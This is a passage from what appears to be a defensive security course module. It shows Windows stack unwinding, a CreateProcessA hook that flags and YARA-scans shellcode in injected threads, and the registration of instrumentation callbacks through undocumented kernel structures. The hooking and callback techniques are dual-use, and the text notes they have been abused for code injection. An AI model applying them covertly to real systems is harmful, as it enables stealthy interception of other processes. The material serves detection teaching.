`SizeOfProlog` specifies the size of the function's prologue, which is `7` in this case. Indeed, the prologue opcodes consist of 7 bytes: `4c 8b dc 48 83 ec 48`.

```shell
0:021> u kernel32+0x1010
KERNEL32!RtlVirtualUnwindStub:
00007ffd`e01e1010 4c8bdc          mov     r11,rsp
00007ffd`e01e1013 4883ec48        sub     rsp,48h
```

The `.fnent` command in WinDbg displays information about the function table entry for a specified function, providing details such as its address and related symbols, but also the same information we previously obtained:

```shell
0:021> .fnent KERNEL32!RtlVirtualUnwindStub
Debugger function entry 000001ce`5eeedc60 for:
(00007ffd`e01e1010)   KERNEL32!RtlVirtualUnwindStub   |  (00007ffd`e01e1060)   KERNEL32!GetNumberFormatWStub
Exact matches:

BeginAddress      = 00000000`00001010
EndAddress        = 00000000`00001053
UnwindInfoAddress = 00000000`00093a08

Unwind info at 00007ffd`e0273a08, 6 bytes
  version 1, flags 0, prolog 7, codes 1
  00: offs 7, unwind op 2, op info 8	UWOP_ALLOC_SMALL.
```

According to [Microsoft's documentation](https://learn.microsoft.com/en-us/cpp/build/exception-handling-x64?view=msvc-170#:~:text=to%204GB%20%2D%208.-,UWOP_ALLOC_SMALL,-(2)%201%20node) on `UWOP_ALLOC_SMALL`:

*“Allocates a small-sized area on the stack. The size of the allocation is calculated as `OpInfo * 8 + 8`, allowing allocations ranging from 8 to 128 bytes.”*

In the context of the `RtlVirtualUnwindStub` function, the `UWOP_ALLOC_SMALL` unwind operation signifies that a small area of stack memory was reserved during the function's prologue. The size of this allocation is determined by the formula `Allocation Size = (OpInfo * 8) + 8`. Since `.fnent` shows an `OpInfo` value of `8`, this results in an allocation size of `72` bytes (which is `0x48` in hexadecimal).

This matches the actual assembly instructions, where the function allocates `0x48` bytes on the stack:

```shell
0:021> u kernel32+0x1010
KERNEL32!RtlVirtualUnwindStub:
00007ffd`e01e1010 4c8bdc          mov     r11,rsp
00007ffd`e01e1013 4883ec48        sub     rsp,48h   <----
```

This is how a debugger or program can determine the amount of space allocated for each stack frame, enabling it to calculate the return address offset for every frame pushed onto the stack.

The `knf` command in WinDbg displays the size of each stack frame, which includes both the allocation size and the size of the return address.

```shell
bp kernelbase!VirtualAlloc

0:006> knf L7
 #   Memory  Child-SP          RetAddr               Call Site
00           000000f6`7510dbf8 00007ffc`7f80d4ef     KERNELBASE!VirtualAlloc
01         8 000000f6`7510dc00 00007ffc`7f9c73be     clr!CExecutionEngine::ClrVirtualAlloc+0x4f
02        70 000000f6`7510dc70 00007ffc`7f8898c7     clr!UnlockedLoaderHeap::GetMoreCommittedPages+0x8e
03        50 000000f6`7510dcc0 00007ffc`7f894588     clr!LoaderHeap::RealAllocAlignedMem+0x17f
04        70 000000f6`7510dd30 00007ffc`7f894a55     clr!StubLinker::LinkInterceptor+0xfb
05        c0 000000f6`7510ddf0 00007ffc`7f894e6b     clr!CTPMethodTable::CreateStubForNonVirtualMethod+0x636
06        a0 000000f6`7510de90 00007ffc`7f9af7ac     clr!MethodDesc::DoPrestub+0xc86
```

Each stack frame displays a return address and a stack pointer offset (Child-SP). To find the previous frame's stack pointer offset, subtract the frame size (which includes the allocated stack space plus 8 bytes for the return address) from the current frame's stack offset.

![Debugging output showing a call stack with memory addresses, child stack pointers, return addresses, and call sites. Includes evaluations of expressions for specific memory addresses related to KERNELBASE!VirtualAlloc and CLR functions.](images/module-311-038.png)

By subtracting the return address size (8 bytes) and dereferencing the pointer at that address, we obtain the return address of each function (`RetAddr`) within the call stack:

```shell
0:006> ? poi(000000f6`7510dbf8 + 8 - 8)
Evaluate expression: 140722447635695 = 00007ffc`7f80d4ef

0:006> ? poi(000000f6`7510dc00 + 70 - 8)
Evaluate expression: 140722449445822 = 00007ffc`7f9c73be

0:006> ? poi(000000f6`7510dc70 + 50 - 8)
Evaluate expression: 140722448144583 = 00007ffc`7f8898c7
```

---

## Inspecting Injected Threads Memory Regions for Process Injection (T1055) Detection

In user-mode, two Win32 API functions, [CaptureStackBackTrace](https://learn.microsoft.com/en-us/windows/win32/api/winnt/nf-winnt-rtlcapturestackbacktrace) and [StackWalk64](https://learn.microsoft.com/en-us/windows/win32/api/dbghelp/nf-dbghelp-stackwalk64), allow retrieving a thread's call stack at any given moment.

These functions perform the necessary operations to unwind the call stack and extract details about each frame. For our purposes, we will use `CaptureStackBackTrace` to identify the memory region from which a call to a sensitive function like `CreateProcessA` originates, especially when the call may have been triggered by shellcode.

For example, shellcode generated by msfvenom often needs to create a `cmd.exe` process, redirecting its input and output streams to Meterpreter. To accomplish this, it invokes the Win32 API function `CreateProcessA`.

Based on this, we will craft `Win32Hook.dll`, which hooks the `CreateProcessA` function. Each time `CreateProcessA` is called, the DLL will unwind the thread's call stack with `CaptureStackBackTrace` and analyze the memory region corresponding to the last return address on the stack (i.e., the first address pushed). This enables us to trace the origin of the call.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The Visual Studio solution <code>Win32Hook</code> contains all the code demonstrated here.</p>
    </div>
</div>

Memory region analysis will be performed using YARA through the `ScanMemoryBuffer` function from `yaradll.dll`, which we have used previously. Scanning will be limited to the regions from which the thread originates, and only when the last return address (i.e., the thread start address) is `unbacked` or `floating`, meaning it does not belong to any known module. The function `IsAddressInKnownModule` provides this information by using [`GetModuleHandleExA`](https://learn.microsoft.com/en-us/windows/win32/api/libloaderapi/nf-libloaderapi-getmodulehandleexa) and [`GetModuleFileNameA`](https://learn.microsoft.com/en-us/windows/win32/api/libloaderapi/nf-libloaderapi-getmodulefilenamea) to verify whether the module containing the last return address on the stack belongs to a known module (i.e., one whose name is known). If this is not the case, the function returns `false`.

```cpp
bool IsAddressInKnownModule(void* address, char* outModuleName, size_t moduleNameSize, void** regionStartAddress, SIZE_T* regionSize) {
    MEMORY_BASIC_INFORMATION mbi;
    if (VirtualQuery(address, &mbi, sizeof(mbi)) == 0) {
        return false;
    }

    if (mbi.State != MEM_COMMIT) {
        return false;
    }

    if (regionStartAddress) {
        *regionStartAddress = mbi.BaseAddress;
    }

    if (regionSize) {
        *regionSize = mbi.RegionSize;
    }

    HMODULE hModule = NULL;
    if (GetModuleHandleExA(
        GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS | GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT,
        (LPCSTR)address, &hModule)) {
        if (GetModuleFileNameA(hModule, outModuleName, (DWORD)moduleNameSize) > 0) {
            return true;
        }
    }

    return false;
}
```

The function `InspectStackTrace()` handles unwinding the stack using `CaptureStackBackTrace` and inspects the last frame. Here, we instruct `CaptureStackBackTrace` to capture a maximum of 10 frames.

For a more detailed and textual display of the functions leading to the `CreateProcessA` call, we also resolve the names of the functions on the call stack. To do this, we use [`SymFromAddr`](https://learn.microsoft.com/en-us/windows/win32/api/dbghelp/nf-dbghelp-symfromaddr) to get the symbol associated with each function address. Beforehand, we initialize the symbols with [`SymInitialize`](https://learn.microsoft.com/en-us/windows/win32/api/dbghelp/nf-dbghelp-syminitialize) and release associated resources with [`SymCleanup`](https://learn.microsoft.com/en-us/windows/win32/api/dbghelp/nf-dbghelp-symcleanup).

All messages are formatted using `snprintf` and then sent to `DebugView++` via `OutputDebugStringA`.

```cpp
void InspectStackTrace()
{
    void* stack[10]; // tab that will contain call stack addresses
    USHORT frames = CaptureStackBackTrace(0, 10, stack, NULL);
    HANDLE process = GetCurrentProcess();

    SymInitialize(process, NULL, TRUE);

    for (USHORT i = 0; i < frames; ++i)
    {
        DWORD64 address = (DWORD64)(stack[i]);

        char moduleName[MAX_PATH] = { 0 };
        void* regionStart = nullptr;
        SIZE_T regionSize = 0;

        bool isInKnownModule = IsAddressInKnownModule((void*)address, moduleName, sizeof(moduleName), &regionStart, &regionSize);

        char buffer[sizeof(SYMBOL_INFO) + MAX_SYM_NAME * sizeof(char)] = { 0 };
        PSYMBOL_INFO symbol = (PSYMBOL_INFO)buffer;
        symbol->SizeOfStruct = sizeof(SYMBOL_INFO);
        symbol->MaxNameLen = MAX_SYM_NAME;

        char msg[512];

        if (SymFromAddr(process, address, 0, symbol))
        {
            if (isInKnownModule) {
                snprintf(msg, sizeof(msg), "#%d: %s - 0x%0llX (Module: %s, RegionBase: %p, RegionSize: %llu bytes)\n", i, symbol->Name, symbol->Address, moduleName, regionStart, regionSize);
            }
            else {
                snprintf(msg, sizeof(msg), "#%d: %s - 0x%0llX (Unknown module, RegionBase: %p, RegionSize: %llu bytes)\n", i, symbol->Name, symbol->Address, regionStart, regionSize);
                ScanMemoryBuffer((const unsigned char*)regionStart, regionSize);
            }
        }
        else
        {
            if (isInKnownModule) {
                snprintf(msg, sizeof(msg), "#%d: [0x%0llX] (symbol not found, Module: %s, RegionBase: %p, RegionSize: %llu bytes)\n", i, address, moduleName, regionStart, regionSize);
            }
            else {
                snprintf(msg, sizeof(msg), "#%d: [0x%0llX] (symbol not found, Unknown module, RegionBase: %p, RegionSize: %llu bytes)\n", i, address, regionStart, regionSize);
                ScanMemoryBuffer((const unsigned char*)regionStart, regionSize);
            }
        }



        OutputDebugStringA(msg);
    }

    SymCleanup(process);
}
```

The `HookedCreateProcessA` function, which replaces `CreateProcessA`, simply analyzes the call stack by invoking `InspectStackTrace` and does nothing else.


```cpp
BOOL WINAPI HookedCreateProcessA(
    LPCSTR lpApplicationName,
    LPSTR lpCommandLine,
    LPSECURITY_ATTRIBUTES lpProcessAttributes,
    LPSECURITY_ATTRIBUTES lpThreadAttributes,
    BOOL bInheritHandles,
    DWORD dwCreationFlags,
    LPVOID lpEnvironment,
    LPCSTR lpCurrentDirectory,
    LPSTARTUPINFOA lpStartupInfo,
    LPPROCESS_INFORMATION lpProcessInformation
)
{
    InspectStackTrace();

    return OriginalCreateProcessA(
        lpApplicationName,
        lpCommandLine,
        lpProcessAttributes,
        lpThreadAttributes,
        bInheritHandles,
        dwCreationFlags,
        lpEnvironment,
        lpCurrentDirectory,
        lpStartupInfo,
        lpProcessInformation
    );
}
```

The hook on `CreateProcessA` is installed using Detours:

```cpp
BOOL InstallHooks()
{
    HMODULE hKernelBase = GetModuleHandleA("kernelbase.dll");

    if (!hKernelBase)
    {
        OutputDebugStringA("Failed to get module handle for kernelbase.dll\n");
        return FALSE;
    }

    OriginalCreateProcessA = (PCreateProcessA)GetProcAddress(hKernelBase, "CreateProcessA");

    if (!OriginalCreateProcessA)
    {
        OutputDebugStringA("Failed to get original function addresses\n");
        return FALSE;
    }

    DetourTransactionBegin();
    DetourUpdateThread(GetCurrentThread());

    DetourAttach(&(PVOID&)OriginalCreateProcessA, HookedCreateProcessA);

    if (DetourTransactionCommit() != NO_ERROR)
    {
        OutputDebugStringA("DetourTransactionCommit failed\n");
        return FALSE;
    }

    return TRUE;
}
```

We also ensure that we resolve the address of `ScanMemoryBuffer` (whose function pointer was defined earlier) from `yaradll.dll`:

```cpp
BOOL APIENTRY DllMain(HMODULE hModule,
    DWORD  ul_reason_for_call,
    LPVOID lpReserved
)
{
    switch (ul_reason_for_call)
    {
    case DLL_PROCESS_ATTACH:

        hYara = GetModuleHandleA("yaradll.dll");
        if (!hYara) {
            return FALSE;
        }

        ScanMemoryBuffer = (YaraScanBufferFn)GetProcAddress(hYara, "ScanMemoryBuffer");
        if (!ScanMemoryBuffer) {
            return FALSE;
        }

        DisableThreadLibraryCalls(hModule);
        InitializeSymbols();
        InstallHooks();
        break;

    case DLL_PROCESS_DETACH:
        RemoveHooks();
        break;

    case DLL_THREAD_ATTACH:
    case DLL_THREAD_DETACH:
        break;
    }

    return TRUE;
}
```

Once our DLL is compiled, we test it on the shellcode dropper `LocalDropper.exe`, which injects and executes msfvenom-generated shellcode from its own local memory.

To do this, we use `InjectDll.exe` to create a new `LocalDropper.exe` process and inject `Win32Hook.dll` into it. We also make sure to include the `/yara` option so that `yaradll.dll` is loaded as well.

```shell
C:\> InjectDll.exe /create /path C:\Low-Level-Detectability\Compiled\LocalDropper.exe /dllpath C:\Low-Level-Detectability\Compiled\Win32hook.dll /yara
```

Once the dropper is launched, it executes the msfvenom shellcode, which spawns a calculator. In `DebugView++`, we can clearly see that the call originated from a memory region containing a Metasploit-specific artifact.

The shellcode called `WinExec`, which, instead of invoking `CreateProcessA` directly, triggered our hooked function. This, in turn, initiated the call stack analysis and detection method.

![Command Prompt shows DLL injection into LocalDropper.exe with successful loading. DebugView++ logs include a YARA rule match for "Windows_Trojan_Metasploit" with details like timestamp and threat name. Calculator app is open.](images/module-311-039.png)

```text
#0: InspectStackTrace - 0x7FFC96101070 (Module: C:\Low-Level-Detectability\Compiled\Win32hook.dll, RegionBase: 00007FFC96101000, RegionSize: 16384 bytes)

#1: HookedCreateProcessA - 0x7FFC96101320 (Module: C:\Low-Level-Detectability\Compiled\Win32hook.dll, RegionBase: 00007FFC96101000, RegionSize: 16384 bytes)

#2: WinExec - 0x7FFCA61F7780 (Module: C:\Windows\System32\KERNEL32.DLL, RegionBase: 00007FFCA61F7000, RegionSize: 102400 bytes)

=================== YARA Rule Match ==================
Timestamp: 2025-07-22 07:17:20
Rule: Windows_Trojan_Metasploit_7bc0f998
Namespace: default
Author: Elastic Security
Rule ID: 7bc0f998-7014-4883-8a56-d5ee00c15aed
Fingerprint: fdb5c665503f07b2fc1ed7e4e688295e1222a500bfb68418661db60c8e75e835
creation_date: 2021-03-23
last_modified: 2021-08-23
Description: Identifies the API address lookup function leverage by metasploit shellcode
threat_name: Windows.Trojan.Metasploit
severity: 84
arch_context: x86
scan_context: file, memory
license: Elastic License v2
os: windows

<SNIP>

#3: [0x1E65C5C00E4] (symbol not found, Unknown module, RegionBase: 000001E65C5C0000, RegionSize: 4096 bytes)
```

The analysis was triggered because the last return address in the call stack did not belong to any legitimate or recognized module. Under normal circumstances, the thread's call stack should begin with the address of the [RtlUserThreadStart](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/xperf/thread-start-functions) function. This is not the case for threads originating from injected code.

Call stack analysis can also reveal other offensive techniques. Elastic Security, for example, uses call stacks as a source of telemetry to detect patterns associated with specific TTPs, such as `direct syscalls`, `indirect syscalls`, or function calls originating from `memory-injected threads`. This enables the creation of detection rules based on suspicious sequences of function calls observed in the stack. [This article](https://www.elastic.co/security-labs/call-stacks-no-more-free-passes-for-malware) clearly explains the process and how thread call stacks are leveraged for defensive purposes.

The call stack can also be used to detect binary exploitation techniques such as [Return Oriented Programming (ROP)](https://en.wikipedia.org/wiki/Return-oriented_programming). When a function is called, the call stack can be inspected for the presence of gadgets preceding the call. A sequence of frames that does not originate from actual `call` instructions, where each address corresponds to a function containing only a single instruction, is a strong indicator of gadget chaining.


# Instrumenting Kernel Returns to User-Mode

---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **InstrumentationCallback Visual Studio Project**: `C:\Low-Level-Detectability\Defensive-Artifacts\InstrumentationCallback`
- **InstrumentationCallback.dll**: `C:\C:\Low-Level-Detectability\Compiled\InstrumentationCallback.dll`

---

## Instrumentation Callbacks

Through this section, we will explore how to intercept and instrument the transition from kernel mode back to a thread after it has completed handling a system call. To achieve this, we will utilize a specific, fully undocumented interception mechanism known as <code>Instrumentation Callbacks</code>.

Instrumentation callbacks are a `per-process` mechanism in Windows that enable a process to register a callback function, which the kernel invokes each time it returns to user-mode after handling a system call. This hooking method also allows us to `trace the system calls` that have been issued by a process's thread. 

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            While inline API hooking allows interception of function calls before they reach the kernel, <code>Instrumentation Callbacks</code> enable observation <code>after</code> the kernel has already processed them.
        </p>
    </div>
</div>

<code>Instrumentation Callbacks</code> consist of a callback function that is invoked every time the kernel returns to user-mode after completing the handling of a system call. This mechanism enables various types of checks, and we will use it in this module to perform some of them.

Initially intended for monitoring and debugging purposes, <code>Instrumentation Callbacks</code> have also been exploited for <a href="https://splintercod3.blogspot.com/p/weaponizing-mapping-injection-with.html">code injection</a> and execution redirection. Let's delve into how this is possible and examine how elements of the user-mode and kernel structures in Windows facilitate the interception of kernel returns to user mode.

---
## Instrumentation Callbacks Structure & Internals

An Instrumentation Callback function must be registered with the undocumented <a href="https://github.com/ionescu007/HookingNirvana/blob/9e4e8e326b9dfd10a7410986486e567e5980f913/instrument/main.c#L23-L28">`PROCESS_INSTRUMENTATION_CALLBACK_INFORMATION`</a> structure, which is defined as follows:

```cpp
typedef struct _PROCESS_INSTRUMENTATION_CALLBACK_INFORMATION
{
    ULONG Version;
    ULONG Reserved;
    PVOID Callback;
  
} PROCESS_INSTRUMENTATION_CALLBACK_INFORMATION, *PPROCESS_INSTRUMENTATION_CALLBACK_INFORMATION;
```

The `Callback` member of this structure will hold a pointer to the defined `callback function`, the one which will be called for each return from the kernel to the user-land regarding a specific process.

After defining the callback, we will configure the structure among the parameters of the undocumented `NtSetInformationProcess` function at runtime to register the callback function. This system call will update the `InstrumentationCallback` field of the `KPROCESS` structure with the callback address, causing this member to store the address of the specified callback function.

```cpp
/**
 * Sets information for the specified process.
 *
 * @param ProcessHandle A handle to the process.
 * @param ProcessInformationClass The type of process information to be set.
 * @param ProcessInformation A pointer to a buffer that contains the process information.
 * @param ProcessInformationLength The size of the buffer pointed to by the ProcessInformation parameter.
 * @return NTSTATUS Successful or errant status.
 */

NTSYSCALLAPI
NTSTATUS
NTAPI
NtSetInformationProcess(
    _In_ HANDLE ProcessHandle,
    _In_ PROCESSINFOCLASS ProcessInformationClass,
    _In_reads_bytes_(ProcessInformationLength) PVOID ProcessInformation,
    _In_ ULONG ProcessInformationLength
    );

```

`NtSetInformationProcess` takes as a parameter a value from the `PROCESSINFOCLASS` enumeration. This enum is not documented by Microsoft, but its values can be found on [`NtDoc`](https://ntdoc.m417z.com/processinfoclass#processinstrumentationcallback-40).

The value that instructs `NtSetInformationProcess` to set the instrumentation callback is `ProcessInstrumentationCallback`. It expects the `ProcessInformation` parameter to point to a structure of type `PROCESS_INSTRUMENTATION_CALLBACK_INFORMATION`, which we previously examined. [According to NtDoc](https://ntdoc.m417z.com/processinfoclass#processinstrumentationcallback-40), the value `ProcessInstrumentationCallback` corresponds to `40` in decimal, which is `0x28` in hexadecimal.

On Windows 10 22H2, the `InstrumentationCallback` member is located at offset `0x3d8` of the `KPROCESS` kernel structure (`KPROCESS+0x3d8`).

```shell
lkd> dt nt!_KPROCESS InstrumentationCallback

   +0x3d8 InstrumentationCallback : Ptr64 Void
```

When the kernel completes handling a system call and the execution flow switches back to user mode, the `KiSetupInstrumentationReturn` function is invoked. It sets the callback address to which the kernel will return, replacing the original return address.

To understand how the kernel invokes the callback during the return to user mode, we will reverse-engineer the Windows kernel (`ntoskrnl.exe`) and examine the sequence of events that take place during this transition after a system call has been executed.

The `KiSetupForInstrumentationReturn` function provides a detailed view of how control is transferred back to the defined callback once the kernel has finished processing the system call.

```cpp
struct _KTHREAD *__fastcall KiSetupForInstrumentationReturn(KTRAP_FRAME *a1)
{
  struct _KTHREAD *result;
  void *InstrumentationCallback; 

  result = KeGetCurrentThread();
  InstrumentationCallback = result->ApcState.Process->InstrumentationCallback;
  if ( InstrumentationCallback )
  {
    if ( a1->SegCs == 0x33 )
    {
      result = (struct _KTHREAD *)a1->Rip;
      a1->R10 = (unsigned __int64)result;
      a1->Rip = (unsigned __int64)InstrumentationCallback;
    }
  }
  return result;
}
```

Clearly, the function receives a parameter of type `KTRAP_FRAME` in the `a1` variable. This structure holds the `register state` of the thread that initiated the system call at the moment the transition from user-mode to kernel-mode occurred.

The `KTHREAD` structure (calling thread kernel object) holds a pointer to the thread's trap frame through its `TrapFrame` member. In a WinDbg kernel debugging session, we can inspect the trap frame of the current thread and view its register state as follows:

```shell
lkd> dx ((_KTHREAD*)&@$curthread.KernelObject)->TrapFrame

	[+0x000] P1Home           : 0x17b273a85d0 [Type: unsigned __int64]
    [+0x008] P2Home           : 0x0 [Type: unsigned __int64]
    [+0x010] P3Home           : 0x0 [Type: unsigned __int64]
    [+0x018] P4Home           : 0xffffa88b00000000 [Type: unsigned __int64]
    [+0x020] P5               : 0x700000000 [Type: unsigned __int64]
    [+0x028] PreviousMode     : 0 [Type: char]
	<SNIP>

lkd> dx ((_KTHREAD*)&@$curthread.KernelObject)->TrapFrame->Rsp
<SNIP> : 0x72af7d710 [Type: unsigned __int64]

lkd> dx ((_KTHREAD*)&@$curthread.KernelObject)->TrapFrame->Rip
<SNIP> : 0x7ffddef91104 [Type: unsigned __int64]

lkd> dx ((_KTHREAD*)&@$curthread.KernelObject)->TrapFrame->Rcx
<SNIP> : 0x17bb8019210 [Type: unsigned __int64]

lkd> dx ((_KTHREAD*)&@$curthread.KernelObject)->TrapFrame->SegCs
<SNIP> : 0x33 [Type: unsigned short]

```

`KiSetupForInstrumentationReturn` begins by retrieving the address of the process's instrumentation callback. This address is stored in the `InstrumentationCallback` member of the `KPROCESS` structure, which can be accessed through the `ApcState` member of the current thread's `KTHREAD` structure. In this case, the `KTHREAD` object is retrieved using the [`KeGetCurrentThread`](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-kegetcurrentthread) function.

Then, the function first checks whether the code is executing in 64-bit user mode. The CS segment value `0x33` corresponds to the 64-bit user-mode code segment. This ensures that execution is redirected to an instrumentation function `only when the context is appropriate`. If the code were running in kernel mode or in 32-bit mode, this redirection would not occur.

Next, the function retrieves the value of `RIP` from the trap frame, which represents the address where the kernel is originally supposed to return in user mode, and stores it in the `R10` register. The instruction pointer `RIP` is then updated with the address of the instrumentation callback, meaning the execution flow `will be redirected to that callback` when transitioning back from kernel mode to user mode.

---

## Defining & Setting Up the Instrumentation Callback

Let's now examine how to set up an instrumentation callback and how it can be used as a `hooking mechanism` to intercept `all system calls` originating from a process's threads without modifying `ntdll.dll`. Our ultimate goal is to implement an instrumentation callback that will be invoked stealthily on every transition from kernel mode back to user mode, once a system call execution is done, affecting as little data as possible.

The `TEB` structure includes two members that store the previous stack pointer and instruction pointer values: `InstrumentationCallbackPreviousSp` holds the former `RSP`, while `InstrumentationCallbackPreviousPc` stores the former `RIP`. 

```shell
lkd> dt _TEB InstrumentationCallbackPreviousPc
ntdll!_TEB
   +0x2d8 InstrumentationCallbackPreviousPc : Uint8B
   
lkd> dt _TEB InstrumentationCallbackPreviousSp
ntdll!_TEB
   +0x2e0 InstrumentationCallbackPreviousSp : Uint8B
```

These fields are undocumented but will later serve to store and restore the original values of `RSP` and `RIP`. This allows the thread to resume its original execution flow after the instrumentation callback has completed, continuing with the function the kernel was `initially meant to return to`. Their purpose will become clearer throughout this section.

Let's take a closer look at how to implement this instrumentation callback in practice to better understand how it works. We will start by setting up an `entry point` to our callback, which we will define as `CallbackEntry`. The purpose of this entry point, which we will implement in `Microsoft Macro Assembler (MASM)`, is straightforward: on every return from kernel mode, `this entry point will be invoked first`. It will capture the thread's context and then transfer execution to `InstrumentationCallback`, which we will later implement in C++ and which will handle the necessary security checks.

However, we must `ensure that the thread's execution continues seamlessly` once the instrumentation callback completes. To achieve this, we need to capture relevant context information at the entry point level, such as the initial value of `RIP` (contained in `R10`) before the instrumentation callback was invoked, so that we can resume execution towards this initial `RIP` once our security checks are done.

#### Seting up the CallbackEntry entry-point (`CallbackEntry.asm`)

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>InstrumentationCallback</code> Visual Studio project contains all of the code demonstrated in this section</p>
    </div>
</div>

Below is the content of `CallbackEntry.asm`, which describes the `CallBackEntry` entry point:

```nasm
EXTERN InstrumentationCallback:proc
EXTERN __imp_RtlCaptureContext:dq

.code

CallBackEntry PROC

	mov     gs:[2e0h], rsp              ; Save current RSP into GS (for later restore)       
	mov     gs:[2d8h], r10              ; Save original RIP (from R10) into GS
	mov     r10, rcx                    ; Save content of RCX in R10
	sub     rsp, 4d0h                   ; Allocate enough space for the CONTEXT struct              
	and     rsp, -10h                   ; Align RSP on 16 bytes boundaries (mandatory)        
	mov     rcx, rsp                    ; RCX = pointer to CONTEXT buffer
	call    __imp_RtlCaptureContext     ; Capture current CPU context into [RCX]
	sub     rsp, 20h                    ; Allocate 32 bytes home space for callee
	call    InstrumentationCallback     ; Call user-defined callback
	int     3                           ; Breakpoint (should not be reached)

CallBackEntry ENDP

END
```

Here is a detailed breakdown of what this entry point does in assembly.

1. The callback entry point (`CallbackEntry`) performs a simple task: on every return from kernel mode to user-land, it captures the values of `RSP` and the initial value of `RIP` (stored in `R10`) and stores them in `InstrumentationCallbackPreviousSp`, and `InstrumentationCallbackPreviousPc` respectively. These two members can be accessed via the `GS` segment register. As previously observed in the `KiSetupForInstrumentationReturn` function, the initial `RIP` value will be stored in the `R10` register. These two values will later be retrieved by the `InstrumentationCallback` function to restore the thread’s original execution flow once the function is done with its analysis tasks.

2. We need enough space on the stack to hold the `CONTEXT` structure, which will be populated by `RtlCaptureContext`. To do this, we use the `sub` instruction to move the stack pointer downward by the size of the `CONTEXT` structure, which is `0x4d0` bytes in size, ensuring there is sufficient space for it. The `CONTEXT` structure size can be checked in WinDbg using `sizeof`:


```shell
  lkd> ?? sizeof(_CONTEXT)
  unsigned int64 0x4d0
```

On x64 Windows, the GS Segment Base `GS:[0]` [points to the beginning of the TEB](https://www.geoffchappell.com/studies/windows/km/ntoskrnl/inc/api/pebteb/teb/index.htm#:~:text=the%20fs%20or%20gs%20register%2C%20for%2032%2Dbit%20and%2064%2Dbit%20code%20respectively%2C%20addresses%20this%20TEB.) structure. Therefore, `GS:[2E0h]` references `InstrumentationCallbackPreviousSp`, and `GS:[2D8h]` similarly references `InstrumentationCallbackPreviousPc`.

3. We ensure that the stack pointer is aligned on 16-byte boundaries as [required](https://learn.microsoft.com/en-us/cpp/build/x64-calling-convention?view=msvc-170#alignment:~:text=The%20primary%20exceptions%20are%20the%20stack%20pointer%20and%20malloc%20or%20alloca%20memory%2C%20which%20are%2016%2Dbyte%20aligned%20to%20aid%20performance.) by the x64 Windows calling convention.

4. We then move the updated stack pointer into `RCX`, which serves as the first argument register according to the x64 calling convention on Windows, so it will point to the `CONTEXT` structure that `RtlCaptureContext` is expected to populate.

5. The [RtlCaptureContext](https://learn.microsoft.com/en-us/windows/win32/api/winnt/nf-winnt-rtlcapturecontext) function captures the context of the calling thread and fills a [CONTEXT](https://learn.microsoft.com/en-us/windows/win32/api/winnt/ns-winnt-context) structure, returning a pointer to it as an output in `RCX`.

6. Now that we have the thread's context at the moment the kernel returns to user mode within that thread, we prepare the call to `InstrumentationCallback` by allocating a 32-byte shadow space on the stack (`sub rsp, 20h`), as required by the Windows x64 calling convention. To capture the thread context, we use the `RtlCaptureContext` function, which is externally defined, just like `InstrumentationCallback`.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0"><code><a href="https://learn.microsoft.com/en-us/cpp/assembler/masm/extern-masm?view=msvc-170">EXTERN</a></code> indicates that a symbol (function or variable) is defined in another module, such as a different DLL or object file, and is not defined within this file. The linker will <code>resolve</code> it during the linking phase.</p>
    </div>
</div>


#### Including MASM files in build 

Note that the following steps are for informational purposes only, to show how to include a `.masm` file in your project's build. The projects included in the lab provided with this module are all preconfigured.

To include a MASM file in a Visual Studio project's build process, right-click on the project, go to `Build Dependencies`, and then select `Build Customizations`:

![Solution Explorer in Visual Studio showing context menu for "InstrumentationCallback" project. Options include Build, Rebuild, and Build Dependencies. "Build Customizations" is highlighted.](images/module-311-042.png)

Then check the `masm` box:

![Visual C++ Build Customization Files window showing available build customization files. "masm(.targets, .props)" is checked and highlighted.](images/module-311-041.png)

Next, right-click on the MASM file you want to include (like `CallbackEntry.masm` here), and in the `Item Type` selection, choose `Microsoft Macro Assembler`.

![CallbackEntry.asm properties, Item Type set to Microsoft Macro Assembler.](images/module-311-040.png)

#### Setting up the InstrumentationCallback function (`dllmain.cpp`)

Now that our entry point `CallBackEntry` is ready, let’s look at how to implement the `InstrumentationCallback` function, which will be called once `CallbackEntry` has captured the thread’s context at the kernel's return time.

First, after importing the necessary header files, we instruct the compiler to apply C-style naming and calling conventions and to prevent name mangling, to make the function accessible from C or other programming languages, including `MASM`:

```cpp
extern "C" void CallBackEntry();
```

The `NtSetInformationProcess` function expects a `PROCESSINFOCLASS` value as its second parameter. However, since the `ProcessInstrumentationCallback` value is undocumented and missing from the enum, we redefine the prototype to allow passing 40 manually, which corresponds to `ProcessInstrumentationCallback`.

```cpp
extern "C" NTSTATUS NTAPI NtSetInformationProcess(
    HANDLE ProcessHandle,
    ULONG ProcessInformationClass,
    PVOID ProcessInformation,
    ULONG ProcessInformationLength
);
```

The goal of the `InstrumentationCallback` function is quite simple: to display the symbols of the triggered system calls along with their corresponding symbol names.

```cpp
extern "C" void InstrumentationCallback(PCONTEXT ctx) {

    ctx->Rip = __readgsqword(0x02d8);
    ctx->Rsp = __readgsqword(0x02e0);
    ctx->Rcx = ctx->R10;

    if (active) {
        NtContinue(ctx, 0);
    }

    active = TRUE;
    
    char symbolBuffer[sizeof(SYMBOL_INFO) + MAX_SYM_NAME] = {};
    PSYMBOL_INFO symbol = (PSYMBOL_INFO)symbolBuffer;
    symbol->SizeOfStruct = sizeof(SYMBOL_INFO);
    symbol->MaxNameLen = MAX_SYM_NAME;

    HANDLE hStdout = GetStdHandle(STD_OUTPUT_HANDLE);

    if (SymFromAddr(GetCurrentProcess(), ctx->Rip, 0, symbol)) {

        ULONG64 arg1 = ctx->Rcx;
        ULONG64 arg2 = ctx->Rdx;
        ULONG64 arg3 = ctx->R8;
        ULONG64 arg4 = ctx->R9;

        ULONG64 arg5 = 0;
        ULONG64 arg6 = 0;

